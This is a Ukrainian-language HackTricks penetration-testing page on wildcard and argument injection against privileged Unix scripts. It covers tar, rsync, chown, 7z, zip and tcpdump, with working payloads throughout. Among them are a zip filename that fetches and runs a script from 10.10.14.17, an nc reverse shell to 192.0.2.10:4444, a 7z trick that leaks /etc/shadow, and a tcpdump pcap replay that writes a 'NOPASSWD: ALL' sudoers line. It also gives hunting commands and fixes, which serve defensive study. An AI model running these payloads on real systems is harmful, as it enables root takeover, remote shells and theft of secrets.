# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>Трюки з підстановними символами

{{#include ../../banners/hacktricks-training.md}}

> Ін’єкція аргументів через підстановку шаблонів (також *glob*) **виникає,** коли привілейований скрипт запускає бінарний файл Unix, як-от `tar`, `chown`, `rsync`, `zip`, `7z`, … з незакритим у лапки шаблоном на кшталт `*`.  
> Оскільки оболонка розгортає шаблон **до** запуску бінарного файла, зловмисник, який може створювати файли в робочому каталозі, здатен створювати імена файлів, що починаються з `-`, аби їх було інтерпретовано як **параметри, а не дані**, фактично підставляючи довільні прапорці чи навіть команди.<sup>[[6]](#references)</sup>
> На цій сторінці зібрано корисні примітиви й результати нещодавніх досліджень станом на 2026 рік.

Щоб дізнатися, як шукати привілейовані завдання, див. [таймери cron і systemd](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md). Про вразливість rsync, специфічну для демона, див. [тестування на проникнення rsync](../../network-services-pentesting/873-pentesting-rsync.md).

## <span class="translation-source-anchor" id="chown--chmod"></span>зміна власника / зміна прав доступу

Можна **скопіювати власника/групу або біти дозволів із еталонного файла** , зловживаючи прапорцем `--reference`, коли підстановний шаблон розгортає ім’я файла, схоже на параметр.<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

Коли root згодом виконує щось на кшталт:

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

Розгорнутий параметр `--reference=.drf.php` перевизначає явно заданого власника/режим, через що відповідні файли успадковують метадані з `.drf.php` (і, за наведених вище умов, стають доступними для запису зловмиснику).<sup>[[6]](#references)</sup>

Перевіряйте весь привілейований допоміжний скрипт, а не лише його рядок із `chown`. Зміна власника може скинути біти set-user-ID або set-group-ID; [POSIX залишає поведінку в привілейованому випадку на розсуд реалізації](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html). Пізніший виклик `chmod` у тому самому завданні може відновити ці біти для файлів, вибраних раніше, і змінити результат. Перш ніж вважати це шляхом до отримання виконуваних привілеїв, перевірте фактичний порядок команд, каталог підстановки з правом запису, поведінку щодо відповідного файла й посилань, кінцеві власника та режим, а також чи підтримує монтування set-user-ID. Якщо допоміжний скрипт неможливо прочитати, ці кроки залишаються невідомими.

*PoC і інструмент*: [`wildpwn`](https://github.com/localh0t/wildpwn) (комбінована атака).<sup>[[7]](#references)</sup>
Див. також класичну статтю DefenseCode з докладним описом.<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>GNU `cp` у привілейованому скрипті

Перевірте скрипт, що запускається від root і копіює файли з робочого каталогу, вибраного його викликачем, за допомогою простого підстановного шаблону, наприклад `cp .version * /etc/app/staged/`, якщо користувач із нижчим рівнем привілеїв може створювати там імена файлів. GNU `cp` може розпізнати ім’я файла з початковим дефісом, отримане внаслідок розгортання `*`, як параметр. Параметр `--preserve=mode` може зберегти біти режиму джерела в новій копії, а `--target-directory` може змінити місце призначення копіювання. Щоб підтвердити будь-який із цих ефектів, потрібно перевірити точну гілку скрипту, стан каталогу призначення, ефективні привілеї, політику файлової системи та поведінку GNU `cp`; сам текст правила sudo або скрипту не доводить можливості підвищення привілеїв. Додавання префікса `./` до операндів або завершення розбору параметрів за допомогою `--` запобігає такому розпізнаванню початкового дефіса в GNU `cp` ([поширені запитання GNU Coreutils](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html), [`cp`](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)).

---

## tar

### GNU tar

Виконуйте довільні команди, зловживаючи функцією **контрольних точок** GNU tar та діями під час досягнення контрольних точок.<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

Щойно root запускає, наприклад, `tar -czf /root/backup.tgz *`, файл `shell.sh` виконується від root.<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>застереження щодо перевизначення компресора bsdtar / macOS

Стандартний `tar` у новіших версіях macOS (на основі `libarchive`) *не* підтримує інтерфейс GNU tar `--checkpoint`, але в документації bsdtar зазначено **--use-compress-program** для вибору зовнішнього компресора.<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
Коли привілейований скрипт запускає `tar -cf backup.tar *`, через `PATH` жертви вибирається `sh`, і bsdtar запускає його як компресор.<sup>[[11]](#references)</sup> Це доводить ін’єкцію параметрів, але саме по собі не є надійним засобом виконання довільних команд: ім’я файла, створене підстановкою шаблону, не може містити `/`, а bsdtar передає архівні дані, а не вибрану зловмисником команду оболонки. Для виконання коду додатково потрібен виконуваний файл, який можна контролювати й знайти через `PATH`, або інший канал аргументів, що дає змогу вказати потрібну програму.

---

## rsync

`rsync` дає змогу перевизначити віддалену оболонку або віддалений двійковий файл за допомогою прапорців командного рядка, таких як `-e` і `--rsync-path`.<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

Якщо root згодом архівує каталог командою `rsync -az * backup:/srv/`, ін’єктований прапорець може запустити оболонку через механізм віддаленої оболонки.<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*: [`wildpwn`](https://github.com/localh0t/wildpwn) (режим `rsync`).

---

## 7-Zip / 7z / 7za

Навіть коли привілейований скрипт *для безпеки* додає до шаблону префікс `--` (щоб вимкнути обробку параметрів), інтерфейс командного рядка 7-Zip підтримує **файли зі списками файлів** , якщо додати перед іменем файла `@`. У поєднанні із символічним посиланням це дає змогу *викрасти довільні файли*.<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

Якщо root виконає щось на кшталт:

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip спробує прочитати `root.txt` (→ `/etc/shadow`) як файл зі списком файлів і завершить роботу з помилкою, **вивівши вміст у stderr**.<sup>[[13]](#references)</sup>

Це працює і з `-- *`, оскільки інтерфейс командного рядка 7-Zip явно приймає як позиційні аргументи звичайні імена файлів і `@listfiles`, тож ім’я файла, буквально записане як `@root.txt`, однаково обробляється особливим чином.<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Ін’єкція через ім’я архіву в Info-ZIP `zip -T`

Окрема вразливість виникає, коли привілейована обгортка **перевіряє архів з іменем, заданим зловмисником** за допомогою `zip -T`, навіть якщо обгортка передає це ім’я як один аргумент у лапках і ніколи не розгортає `*`. У вразливих Unix-збірках Info-ZIP шлях до архіву підставляється в команду для запуску засобу перевірки. Метасимволи оболонки в **імені файлу** архіву, а не в записі архіву й не в ін’єктованому параметрі `-TT`, можуть призвести до виконання команд із правами обгортки.<sup>[[19]](#references)[[20]](#references)</sup>

Перевірте, чи встановлений пакет містить виправлення: у Debian це виправлено у версії `zip` 3.0-16, а у версіях із виправленнями, перенесеними постачальниками, номер версії може відрізнятися. Збірка `zip` для macOS у первинному звіті не була вразливою.<sup>[[19]](#references)[[21]](#references)</sup>

У тимчасовому тестовому каталозі на вразливій збірці ця нешкідлива проба створює архів, буквальне ім’я якого містить синтаксис оболонки, а потім просить `zip -T` перевірити його. Файл-маркер демонструє, що команда засобу перевірки була інтерпретована оболонкою; для цього **не** потрібно контролювати вміст архіву — достатньо створити коректний архів.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>Імена файлів учасників, схожі на параметри

Є ще два практичні прийоми, які можна застосувати, коли програма передає контрольовані користувачем імена файлів до `zip` (через шаблон підстановки або перелічуючи імена без `--`). Для цього потрібно контролювати аргументи, що передаються як *учасники* , а не шлях до архіву.<sup>[[2]](#references)[[3]](#references)</sup>

- Віддалене виконання коду через тестовий механізм: `-T` вмикає «перевірку архіву», а `-TT <cmd>` замінює програму-перевірку на довільну програму (повна форма: `--unzip-command <cmd>`). Якщо можна ін’єктувати імена файлів, що починаються з `-`, розділіть прапорці між окремими іменами файлів, щоб працював розбір коротких параметрів.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

Примітки
- НЕ використовуйте одне ім’я файла на кшталт `'-T -TT <cmd>'` — короткі параметри розбираються посимвольно, і це не спрацює. Використовуйте окремі токени, як показано.<sup>[[3]](#references)</sup>
- Якщо застосунок видаляє косі риски з імен файлів, завантажте файл із простого хоста/IP-адреси (шлях за замовчуванням — `/index.html`), збережіть його локально за допомогою `-O`, а потім виконайте.<sup>[[3]](#references)</sup>
- Щоб налагодити розбір, скористайтеся `-sc` (показати оброблені аргументи argv) або `-h2` (докладніша довідка) — це допоможе зрозуміти, як обробляються ваші токени.<sup>[[3]](#references)</sup>

Приклад (локальна поведінка у zip 3.0).<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- Витік даних: якщо вебрівень виводить stdout/stderr команди `zip` (що часто трапляється в простих обгортках), ін’єктовані прапорці, як-от `--help`, або помилки через некоректні параметри з’являться у відповіді HTTP. Це підтверджує ін’єкцію командного рядка й допомагає налаштувати корисне навантаження.<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>Додаткові кандидати для ін’єкції параметрів

Коли привілейована обгортка розгортає шаблон із символом узагальнення для каталогу, доступного для запису, варто перевірити ці задокументовані механізми передавання параметрів.<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| Бінарний файл | Параметр для зловживання | Ефект |
| --- | --- | --- |
| `flock` | `-c <cmd>` | Передавання командного рядка оболонці |
| `git`   | `-c core.sshCommand=<cmd>` | Використання `<cmd>` замість SSH для отримання/надсилання даних Git |
| `scp`   | `-S <program>` | Використання альтернативної програми з’єднання, сумісної з SSH |

Ці примітиви корисно перевіряти на додачу до класичних випадків із *tar/rsync/zip* .

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>Пошук уразливих обгорток і завдань

Нещодавні розбори випадків і рекомендації з виявлення свідчать, що ін’єкція через шаблони з узагальненнями/argv — це вже не лише проблема **cron + tar** .<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup> Той самий клас помилок знову трапляється в:

- вебфункціях, які «завантажують усе у вигляді zip/tar» з каталогів завантаження, контрольованих зловмисником
- оболонках налагодження від постачальників/пристроїв, які надають обгортку для **tcpdump** із полями назви файлу/фільтра, контрольованими зловмисником
- завданнях резервного копіювання або ротації, які запускають `tar`, `rsync`, `7z`, `zip`, `chown` або `chmod` для каталогів, доступних для запису

Корисні команди для первинного аналізу (виклик `pspy` використовує задокументовані параметри для відстеження процесів/подій у файловій системі та інтервалу).<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

Швидкі евристики:

- `-- *` — гарне виправлення для багатьох інструментів GNU, але **не** для `7z`/`7za`, оскільки `@listfiles` обробляються окремо.<sup>[[13]](#references)</sup>
- Для `zip` шукайте обгортки, які безпосередньо перераховують імена файлів, контрольовані користувачем; розбиття коротких параметрів (`-T` + `-TT <cmd>`) усе ще працює навіть без шаблону оболонки.<sup>[[2]](#references)[[3]](#references)</sup>
- Для `tcpdump` звертайте особливу увагу на обгортки, які дають змогу керувати **назвами вихідних файлів**, **налаштуваннями ротації** або аргументами **відтворення файлу захоплення** .<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>Механізми ротації tcpdump (-G/-W/-z): віддалене виконання коду через ін’єкцію argv в обгортках

Якщо обмежена оболонка або обгортка постачальника формує командний рядок `tcpdump`, об’єднуючи поля, контрольовані користувачем (наприклад, параметр «назва файлу»), без належного екранування/перевірки, можна непомітно передати додаткові прапорці `tcpdump`. Поєднання `-G` (ротація за часом), `-W` (обмеження кількості файлів) і `-z <cmd>` (команда після ротації) дає змогу виконувати довільні команди від імені користувача, який запускає tcpdump (часто це root на пристроях).<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- Можна впливати на `argv`, переданий `tcpdump` (наприклад, через обгортку на кшталт `/debug/tcpdump --filter=... --file-name=<HERE>`).<sup>[[4]](#references)[[18]](#references)</sup>
- Обгортка не очищує пробіли й токени, що починаються з `-`, у полі назви файлу.<sup>[[4]](#references)</sup>

Класичний PoC (виконує скрипт зворотного shell із доступного для запису шляху).<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1` виконує ротацію щосекунди, а `-W 1` зупиняється після одного ротованого файла; захоплення має отримати відповідний пакет до ротації.<sup>[[18]](#references)</sup>
- `-z <cmd>` запускає команду після ротації один раз для кожної ротації та передає шлях до закритого файла збереження як аргумент; переконайтеся, що обробка аргументів скриптом/інтерпретатором відповідає вашому корисному навантаженню.<sup>[[18]](#references)</sup>

Варіанти без знімного носія:

- Якщо у вас є інший примітив для запису файлів (наприклад, окрема обгортка команд, яка дозволяє перенаправляти вивід), помістіть скрипт у відомий шлях і запустіть `-z /path/script.sh`; за потреби скрипт має сам викликати `/bin/sh`.<sup>[[18]](#references)</sup>
- Якщо обгортка постачальника дає змогу вибрати шлях для ротованого файла, перевіряйте керування цим шляхом лише разом із командою після ротації, яка обробляє аргумент із шляхом до файла збереження; саме по собі керування шляхом не запускає вміст файла.<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers: tcpdump із шаблонами підстановки/додатковими аргументами → довільний запис/читання та root

Приклад помилкового налаштування sudoers:<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

Правило залишає доступними кілька параметрів відповідно до задокументованого парсера tcpdump:<sup>[[3]](#references)[[18]](#references)</sup>
- Шаблон `*` і дозвільні шаблони обмежують лише перший аргумент `-w`. `tcpdump` приймає кілька параметрів `-w`; діє останній.<sup>[[3]](#references)[[18]](#references)</sup>
- Правило не фіксує інші параметри, тож дозволені `-Z`, `-r`, `-V` тощо.<sup>[[3]](#references)[[18]](#references)</sup>

Нижче задокументовано відповідні примітиви.<sup>[[3]](#references)[[18]](#references)</sup>
- Перевизначення шляху призначення другим `-w` (перший лише задовольняє правило sudoers).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Обхід шляху всередині першого `-w`, щоб вийти за межі обмеженого дерева.<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- Примусове встановлення власника виводу за допомогою `-Z root` (створює файли, власником яких є root, будь-де).<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- PCAP-структурований запис шляхом повторного відтворення створеного дампа через `-r`. Вивід `-w` містить бінарні заголовки PCAP, тому це **не** універсальний спосіб довільного запису точних байтів. Текстовий обробник, наприклад sudoers, може прийняти наступний рядок корисного навантаження, навіть відхиливши заголовок як синтаксично некоректний; перш ніж покладатися на цей спосіб запису, перевірте поведінку обробника.<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>Повторне відтворення PCAP із вбудованим рядком sudoers</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- Довільне читання файлів/витік секретів за допомогою `-V <file>` (обробляє список файлів збереження). Діагностика помилок часто повторює рядки, розкриваючи вміст.<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [GTFOBins — tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins — zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf — дамп HTB: впровадження аргументів zip для RCE + підвищення привілеїв через помилкову конфігурацію sudo для tcpdump](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG — повний ланцюжок експлойтів](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic — виявлено потенційний доступ до shell через впровадження шаблону підстановки](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [Назад у майбутнє: безконтрольне використання шаблонів підстановки Unix (DefenseCode)](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [виклик GNU Coreutils `chown`](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [виклик GNU Coreutils `chmod`](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [контрольні точки GNU tar](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [довідник bsdtar(1)](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [довідник rsync(1)](https://download.samba.org/pub/rsync/rsync.1)
- [13] [синтаксис командного рядка 7-Zip](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [довідник flock(1)](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [довідник OpenBSD `scp`](https://man.openbsd.org/scp)
- [18] [довідник tcpdump(8)](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Гаррі Сінтонен — ін’єкція команд через параметр тестування Info-ZIP](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security — розкриття інформації про ін’єкцію команд через параметр тестування Info-ZIP](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian — виправлення ін’єкції команд в Info-ZIP](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
